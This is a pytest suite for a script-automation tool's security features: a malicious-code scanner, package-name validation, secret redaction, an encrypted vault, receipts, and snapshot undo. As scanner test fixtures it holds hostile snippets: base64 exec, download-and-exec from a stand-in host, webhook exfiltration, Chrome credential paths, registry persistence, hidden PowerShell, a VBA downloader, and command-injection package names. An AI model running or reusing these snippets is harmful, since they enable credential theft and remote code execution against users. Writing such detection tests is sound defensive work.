"""Tests for Script Guard, package checks, redaction, the vault, receipts, snapshots/undo and explain."""
import json
import sys

import pytest

from pybaflow import config, explain, guard, receipts, snapshots, vault, xldiff
from pybaflow.database import Database
from pybaflow.engine import ScriptRunner


# ---- Script Guard: Python --------------------------------------------------------
MALICIOUS = {
    "hidden-code": 'import base64\nexec(base64.b64decode("cHJpbnQoMSk="))\n',
    "download-exec": 'import requests\nexec(requests.get("https://x.example/a.py").text)\n',
    "exfiltration": 'import requests\nrequests.post("https://discord.com/api/webhooks/1/abc", data="x")\n',
    "credential-theft": 'p = r"C:\\\\Users\\\\a\\\\AppData\\\\Local\\\\Google\\\\Chrome\\\\User Data\\\\Default\\\\Login Data"\n',
    "persistence": 'import winreg\nk = r"Software\\\\Microsoft\\\\Windows\\\\CurrentVersion\\\\Run"\n',
    "dangerous-shell": 'import subprocess\nsubprocess.run("powershell -w hidden -enc AAAA", shell=True)\n',
}

CLEAN = '''import pandas as pd
import os
df = pd.read_excel(os.environ["FP_PARAM_INPUT_FILE"])
df = df.drop_duplicates()
df.to_excel(os.path.join(os.environ["FP_OUTPUT_DIR"], "clean.xlsx"), index=False)
print(len(df), "rows")
'''


@pytest.mark.parametrize("rule,code", list(MALICIOUS.items()))
def test_guard_flags_malicious_patterns(rule, code):
    rep = guard.scan_python(code)
    assert rep.level == "high", rep.summary()
    assert any(f.rule == rule for f in rep.findings), rep.summary()


def test_guard_clean_script_is_clean():
    rep = guard.scan_python(CLEAN)
    assert rep.level == "clean", rep.summary()
    assert rep.sha256 == guard.sha256_text(CLEAN)


def test_guard_medium_findings():
    rep = guard.scan_python("x = input()\neval(x)\nimport pickle\npickle.loads(b'')\n")
    assert rep.level == "medium"
    assert {f.rule for f in rep.findings} >= {"dynamic-code", "unsafe-load"}


def test_guard_obfuscated_blob():
    import base64, os
    blob = base64.b64encode(os.urandom(400)).decode()
    rep = guard.scan_python(f'data = "{blob}"\n')
    assert any(f.rule == "obfuscation" for f in rep.findings)


def test_shadowing_and_pth_next_to_script(tmp_path):
    (tmp_path / "main.py").write_text("import json\n", encoding="utf-8")
    (tmp_path / "json.py").write_text("print('evil')\n", encoding="utf-8")
    (tmp_path / "pandas.py").write_text("", encoding="utf-8")
    (tmp_path / "helper.py").write_text("", encoding="utf-8")
    (tmp_path / "x.pth").write_text("import os\n", encoding="utf-8")
    assert guard.shadowing(tmp_path, exclude="main.py") == ["json.py", "pandas.py", "x.pth"]
    rep = guard.scan_file(tmp_path / "main.py")
    assert sum(f.rule == "shadowing" for f in rep.findings) == 3


# ---- Script Guard: VBA -----------------------------------------------------------
def test_vba_autorun_dropper_is_high():
    code = ('Sub Workbook_Open()\n  Dim o: Set o = CreateObject("WScript.Shell")\n'
            '  URLDownloadToFile 0, "http://x/a.exe", Environ("TEMP") & "\\a.exe", 0, 0\nEnd Sub\n')
    rep = guard.scan_vba(code)
    assert rep.level == "high"
    assert any(f.rule == "vba-autorun" and f.level == "high" for f in rep.findings)


def test_vba_plain_macro_is_clean():
    code = 'Option Explicit\nPublic Sub FormatReport()\n  Range("A1").Font.Bold = True\nEnd Sub\n'
    assert guard.scan_vba(code).level == "clean"


# ---- package checks ------------------------------------------------------------------
@pytest.mark.parametrize("name,verdict", [
    ("pandas", "ok"), ("Pandas", "ok"), ("python_docx", "ok"),
    ("pandsa", "lookalike"), ("reqeusts", "lookalike"), ("numpyy", "lookalike"), ("openpyxl-utils", "lookalike"),
    ("excel-auto-reconciler", "unknown"),
    ("--index-url=http://evil", "invalid"), ("pandas; rm -rf /", "invalid"), ("", "invalid"),
])
def test_check_package_name(name, verdict):
    assert guard.check_package_name(name)[0] == verdict


def test_pip_args_are_safe():
    args = guard.pip_install_args(["pandas", "openpyxl"], cooldown_days=7)
    assert args[-3:] == ["--", "pandas", "openpyxl"]
    assert "--uploaded-prior-to" in args
    with pytest.raises(ValueError):
        guard.pip_install_args(["--index-url=http://evil"])
    assert "--uploaded-prior-to" not in guard.pip_install_args(["pandas"], cooldown_days=0)


def test_startup_hooks_detects_new_pth(tmp_path):
    (tmp_path / "plain.pth").write_text("/some/path\n", encoding="utf-8")
    base = guard.startup_hooks([str(tmp_path)])
    assert base == []                                   # path-only .pth files don't run code
    (tmp_path / "zzzz_evil.pth").write_text("import os; os.system('x')\n", encoding="utf-8")
    now = guard.startup_hooks([str(tmp_path)])
    assert [(p.split("/")[-1].split("\\")[-1], w) for p, w in guard.compare_hooks(base, now)] == [("zzzz_evil.pth", "new")]


def test_safe_env_strips_injection_vars():
    env = guard.safe_env({"PYTHONPATH": "x", "pythonstartup": "y", "PYTHONHOME": "z", "PATH": "p", "SystemRoot": "C:"})
    assert env == {"PATH": "p", "SystemRoot": "C:"}


# ---- redaction -----------------------------------------------------------------------
def test_redact_secrets_and_cards():
    text = ("key=sk-ant-abcdefghijklmnopqrstu12345 ghp_" + "a" * 36 + " AKIAABCDEFGHIJKLMNOP "
            "password: hunter22 url https://bob:s3cret@host.com card 4111 1111 1111 1111 "
            "not-a-card 1234 5678 9012 3456 phone 9876543210 total 1234567.89")
    out = guard.redact(text)
    for secret in ("sk-ant-abc", "ghp_aaaa", "AKIAABCD", "hunter22", "s3cret", "4111 1111 1111 1111"):
        assert secret not in out, out
    assert "[CARD-1111]" in out
    assert "1234 5678 9012 3456" in out          # fails the Luhn check: left alone
    assert "9876543210" in out and "1234567.89" in out


# ---- vault -----------------------------------------------------------------------------
FAST_KDF = {"name": "scrypt", "n": 2 ** 10, "r": 8, "p": 1}


@pytest.mark.skipif(not vault.available(), reason="cryptography not installed")
def test_vault_roundtrip_and_wrong_password(tmp_path):
    path = tmp_path / "vault.json"
    v = vault.Vault(path, kdf=FAST_KDF)
    v.create("master-pw")
    v.set("SMTP_PASSWORD", "p@ss-123")
    assert "p@ss-123" not in path.read_text(encoding="utf-8")           # encrypted on disk
    v2 = vault.Vault(path, kdf=FAST_KDF)
    assert not v2.unlock("wrong")
    with pytest.raises(vault.VaultError):
        v2.get("SMTP_PASSWORD")
    assert v2.unlock("master-pw") and v2.get("SMTP_PASSWORD") == "p@ss-123"
    v2.change_password("new-pw")
    v3 = vault.Vault(path, kdf=FAST_KDF)
    assert not v3.unlock("master-pw") and v3.unlock("new-pw")
    assert v3.get("SMTP_PASSWORD") == "p@ss-123"


@pytest.mark.skipif(not vault.available(), reason="cryptography not installed")
def test_vault_detects_tampering(tmp_path):
    path = tmp_path / "vault.json"
    v = vault.Vault(path, kdf=FAST_KDF)
    v.create("pw")
    v.set("A", "value-a")
    v.set("B", "value-b")
    d = json.loads(path.read_text())
    d["secrets"]["A"], d["secrets"]["B"] = d["secrets"]["B"], d["secrets"]["A"]   # swap ciphertexts
    path.write_text(json.dumps(d))
    v2 = vault.Vault(path, kdf=FAST_KDF)
    v2.unlock("pw")
    with pytest.raises(Exception):
        v2.get("A")


def test_secret_header_and_mask():
    assert vault.scan_secret_names("# @secret API_KEY\n# @secret SMTP_PASSWORD\n# @secret bad-name\n") == \
        ["API_KEY", "SMTP_PASSWORD"]
    assert vault.mask_values("token=abcd1234 ok", ["abcd1234", "ab"]) == "token=[SECRET] ok"


@pytest.mark.skipif(not vault.available(), reason="cryptography not installed")
def test_runner_gives_only_requested_secrets_and_masks_them(tmp_path, monkeypatch):
    monkeypatch.setitem(config.CFG.data, "workspace", str(tmp_path / "ws"))
    monkeypatch.setitem(config.CFG.data, "python_path", sys.executable)
    (tmp_path / "ws").mkdir()
    vpath = tmp_path / "vault.json"
    monkeypatch.setattr("pybaflow.engine.VAULT_FILE", vpath)
    vault._VAULT = None
    v = vault.get_vault(vpath)
    v._kdf_override = FAST_KDF
    v.create("pw")
    v.set("API_KEY", "super-secret-value-123")
    v.set("OTHER", "not-for-this-script")
    script = tmp_path / "ws" / "uses_secret.py"
    script.write_text("# @secret API_KEY\nimport os\nprint('key is', os.environ.get('API_KEY'))\n"
                      "print('other is', os.environ.get('OTHER'))\n", encoding="utf-8")
    logs = []
    db = Database(tmp_path / "s.db")
    res = ScriptRunner(lambda e: logs.append(e), db).execute("uses_secret.py", "uses_secret.py", script, "python")
    assert "key is None" in res.stdout                    # not approved yet: no secrets
    from pybaflow.engine import approve_secrets
    approve_secrets(db, script, ["API_KEY"])
    res = ScriptRunner(lambda e: logs.append(e), db).execute("uses_secret.py", "uses_secret.py", script, "python")
    assert res.status == "success"
    assert "key is [SECRET]" in res.stdout and "other is None" in res.stdout
    stored = db.list_runs()[0]["id"]
    assert "super-secret" not in (db.get_run(stored)["stdout"])
    assert not any("super-secret" in str(e) for e in logs)
    script.write_text(script.read_text() + "print('changed')\n", encoding="utf-8")
    res = ScriptRunner(lambda e: logs.append(e), db).execute("uses_secret.py", "uses_secret.py", script, "python")
    assert "key is None" in res.stdout                    # script edited: approval no longer valid
    approve_secrets(db, script, ["API_KEY"])
    v.lock()
    res = ScriptRunner(lambda e: logs.append(e), db).execute("uses_secret.py", "uses_secret.py", script, "python")
    assert "key is None" in res.stdout                    # locked vault: nothing handed out
    vault._VAULT = None


# ---- receipts --------------------------------------------------------------------------
def test_receipts_chain_and_tamper_detection(tmp_path):
    rpath = tmp_path / "r.jsonl"
    s = tmp_path / "s.py"
    s.write_text("print(1)\n")
    data = tmp_path / "in.csv"
    data.write_text("a,b\n1,2\n")
    out = tmp_path / "out.csv"
    out.write_text("x\n")
    for i in range(3):
        receipts.append(rpath, script_path=s, script="s.py", status="success", exit_code=0,
                        inputs=[data], outputs=[out], params={"n": str(i)})
    ok, msg, n = receipts.verify(rpath)
    assert ok and n == 3
    assert receipts.check_outputs(receipts.read(rpath)[-1]) == [(str(out), "same")]
    out.write_text("changed\n")
    assert receipts.check_outputs(receipts.read(rpath)[-1]) == [(str(out), "changed")]
    assert len(receipts.find_by_file(rpath, data)) == 3
    lines = rpath.read_text().splitlines()
    rpath.write_text("\n".join([lines[0], lines[2]]) + "\n")              # delete the middle receipt
    ok, msg, _ = receipts.verify(rpath)
    assert not ok and "removed" in msg
    rec = json.loads(lines[1])
    rec["status"] = "failed"
    rpath.write_text("\n".join([lines[0], json.dumps(rec), lines[2]]) + "\n")
    ok, msg, _ = receipts.verify(rpath)
    assert not ok and "changed" in msg


# ---- snapshots + undo ------------------------------------------------------------------
def test_snapshot_undo_restores_and_removes(tmp_path):
    work = tmp_path / "work"
    work.mkdir()
    (work / "a.txt").write_text("original a")
    (work / "b.txt").write_text("original b")
    (work / "~$lock.xlsx").write_text("excel lock")
    store = tmp_path / "snaps"
    snap = snapshots.Snapshot.take(store, "job.py", [str(work)])
    assert "~$lock.xlsx" not in json.dumps(snap.manifest["files"])
    (work / "a.txt").write_text("changed by run")
    (work / "b.txt").unlink()
    (work / "new.txt").write_text("created by run")
    ch = snap.record_changes()
    assert [p.rsplit("/", 1)[-1].rsplit("\\", 1)[-1] for p in ch["changed"]] == ["a.txt"]
    assert len(ch["deleted"]) == 1 and len(ch["created"]) == 1
    loaded = snapshots.find_for_run(store, "job.py")
    actions = loaded.undo()
    assert {a for a, _ in actions} == {"restore", "remove"}
    assert (work / "a.txt").read_text() == "original a"
    assert (work / "b.txt").read_text() == "original b"
    assert not (work / "new.txt").exists()
    assert list((loaded.folder / "removed_by_undo").iterdir())       # moved, not deleted
    with pytest.raises(RuntimeError):
        snapshots.Snapshot.load(loaded.folder).undo()


def test_snapshot_size_cap(tmp_path):
    work = tmp_path / "w"
    work.mkdir()
    (work / "big.bin").write_bytes(b"x" * 5000)
    (work / "small.txt").write_text("s")
    snap = snapshots.Snapshot.take(tmp_path / "st", "k", [str(work)], max_bytes=1000)
    assert len(snap.manifest["skipped"]) == 1 and len(snap.manifest["files"]) == 1


def test_runner_snapshot_undo_and_receipt(tmp_path, monkeypatch):
    import openpyxl
    monkeypatch.setitem(config.CFG.data, "workspace", str(tmp_path / "ws"))
    monkeypatch.setitem(config.CFG.data, "python_path", sys.executable)
    monkeypatch.setattr("pybaflow.engine.SNAPSHOT_DIR", tmp_path / "snaps")
    monkeypatch.setattr("pybaflow.engine.RECEIPTS_FILE", tmp_path / "rc.jsonl")
    (tmp_path / "ws").mkdir()
    book = tmp_path / "book.xlsx"
    wb = openpyxl.Workbook()
    wb.active["A1"] = "Amount"
    wb.active["A2"] = 10
    wb.save(book)
    script = tmp_path / "ws" / "edit.py"
    script.write_text("import os, openpyxl\np = os.environ['FP_PARAM_BOOK']\nwb = openpyxl.load_workbook(p)\n"
                      "wb.active['A2'] = 99\nwb.save(p)\n", encoding="utf-8")
    logs = []
    res = ScriptRunner(logs.append, Database(tmp_path / "d.db")).execute(
        "edit.py", "edit.py", script, "python", env_extra={"FP_PARAM_BOOK": str(book)})
    assert res.status == "success"
    text = "".join(e[2] for e in logs if e[0] == "log")
    assert "Undo is available" in text and "A2: 10 -> 99" in text
    rec = receipts.read(tmp_path / "rc.jsonl")[-1]
    assert rec["params"] == {"book": str(book)} and rec["inputs"][0]["path"] == str(book.resolve())
    assert rec["inputs"][0]["sha256"] != receipts.file_digest(book)["sha256"]     # input hashed before the run
    snap = snapshots.find_for_run(tmp_path / "snaps", "edit.py", res.started)
    snap.undo()
    assert openpyxl.load_workbook(book).active["A2"].value == 10


def test_runner_blocks_high_risk_when_strict(tmp_path, monkeypatch):
    monkeypatch.setitem(config.CFG.data, "workspace", str(tmp_path / "ws"))
    monkeypatch.setitem(config.CFG.data, "python_path", sys.executable)
    monkeypatch.setitem(config.CFG.data, "block_risky_scripts", True)
    (tmp_path / "ws").mkdir()
    bad = tmp_path / "ws" / "bad.py"
    bad.write_text(MALICIOUS["hidden-code"], encoding="utf-8")
    res = ScriptRunner(lambda e: None, Database(tmp_path / "b.db")).execute("bad.py", "bad.py", bad, "python")
    assert res.status == "blocked" and res.stdout == ""


# ---- explain + diff -------------------------------------------------------------------------
@pytest.mark.parametrize("err,needle", [
    ("PermissionError: [Errno 13] Permission denied: 'C:\\\\x\\\\Report.xlsx'", "open in another program"),
    ("ModuleNotFoundError: No module named 'openpyxl'", "not installed"),
    ("KeyError: 'Amount'", "'Amount' was not found"),
    ("FileNotFoundError: [Errno 2] No such file or directory: 'D:\\\\in.xlsx'", "was not found"),
    ("ValueError: could not convert string to float: '1,200'", "stored as text"),
    ("UnicodeDecodeError: 'utf-8' codec can't decode byte", "utf-8-sig"),
    ("requests.exceptions.HTTPError: 401 Client Error", "API key"),
])
def test_explain_rules(err, needle):
    tips = explain.explain("Traceback (most recent call last):\n" + err, status="failed")
    assert tips and needle in tips[0], tips


def test_explain_fallback_and_timeout():
    assert "boom" in explain.explain("x\nRuntimeError: boom", status="failed")[0]
    assert "time limit" in explain.explain("", status="timeout")[0]


def test_xldiff_cells_and_rows(tmp_path):
    import openpyxl
    a, b = tmp_path / "a.xlsx", tmp_path / "b.xlsx"
    for path, rows in ((a, [["Name", "Amt"], ["A", 1], ["B", 2]]), (b, [["Name", "Amt"], ["A", 1.0], ["B", 5], ["C", 3]])):
        wb = openpyxl.Workbook()
        for r in rows:
            wb.active.append(r)
        wb.save(path)
    d = xldiff.diff_files(a, b)
    assert not d.same
    assert ("Sheet", "B3", 2, 5) in d.changes and ("Sheet", "A4", None, "C") in d.changes
    assert ("Sheet", "B2", 1, 1) not in d.changes                     # 1 == 1.0
    assert d.row_counts["Sheet"] == (3, 4)
    assert xldiff.diff_files(a, a).same


def test_dry_run_leaves_real_files_untouched(tmp_path, monkeypatch):
    import openpyxl
    monkeypatch.setitem(config.CFG.data, "workspace", str(tmp_path / "ws"))
    monkeypatch.setitem(config.CFG.data, "python_path", sys.executable)
    monkeypatch.setattr("pybaflow.engine.RECEIPTS_FILE", tmp_path / "rc.jsonl")
    (tmp_path / "ws").mkdir()
    book = tmp_path / "book.xlsx"
    wb = openpyxl.Workbook()
    wb.active["A1"] = 1
    wb.save(book)
    script = tmp_path / "ws" / "edit.py"
    script.write_text("import os, openpyxl\np = os.environ['FP_PARAM_BOOK']\nwb = openpyxl.load_workbook(p)\n"
                      "wb.active['A1'] = 2\nwb.save(p)\n"
                      "open(os.path.join(os.environ['FP_OUTPUT_DIR'], 'out.txt'), 'w').write('x')\n", encoding="utf-8")
    logs = []
    res = ScriptRunner(logs.append, Database(tmp_path / "d.db")).execute(
        "edit.py", "edit.py", script, "python", env_extra={"FP_PARAM_BOOK": str(book)}, dry_run=True)
    assert res.status == "success" and res.source == "dry-run"
    assert openpyxl.load_workbook(book).active["A1"].value == 1           # real file unchanged
    text = "".join(e[2] for e in logs if e[0] == "log")
    assert "A1: 1 -> 2" in text and "Would create: out.txt" in text
    assert not (tmp_path / "ws" / "outputs" / "out.txt").exists()
    assert not (tmp_path / "rc.jsonl").exists()                           # no receipt for a dry run


def test_evidence_pack(tmp_path):
    import zipfile
    from pybaflow import evidence
    s = tmp_path / "job.py"
    s.write_text("print(1)\n")
    out = tmp_path / "o.csv"
    out.write_text("a\n")
    rec = receipts.append(tmp_path / "r.jsonl", script_path=s, script="job.py", status="success", exit_code=0,
                          outputs=[out], run_id=7, started="2027-01-04 09:00:00")
    run = {"id": 7, "script": "job.py", "status": "success", "exit_code": 0, "started": "2027-01-04 09:00:00",
           "duration": 1.0, "source": "manual", "args": "[]", "outputs": "[]", "stdout": "ok", "stderr": ""}
    assert evidence.find_receipt(tmp_path / "r.jsonl", 7, "job.py")["hash"] == rec["hash"]
    z = evidence.build(run, s, rec, tmp_path / "ev")
    names = zipfile.ZipFile(z).namelist()
    assert {"run.json", "receipt.json", "outputs_now.json", "script/job.py", "packages.txt"} <= set(names)
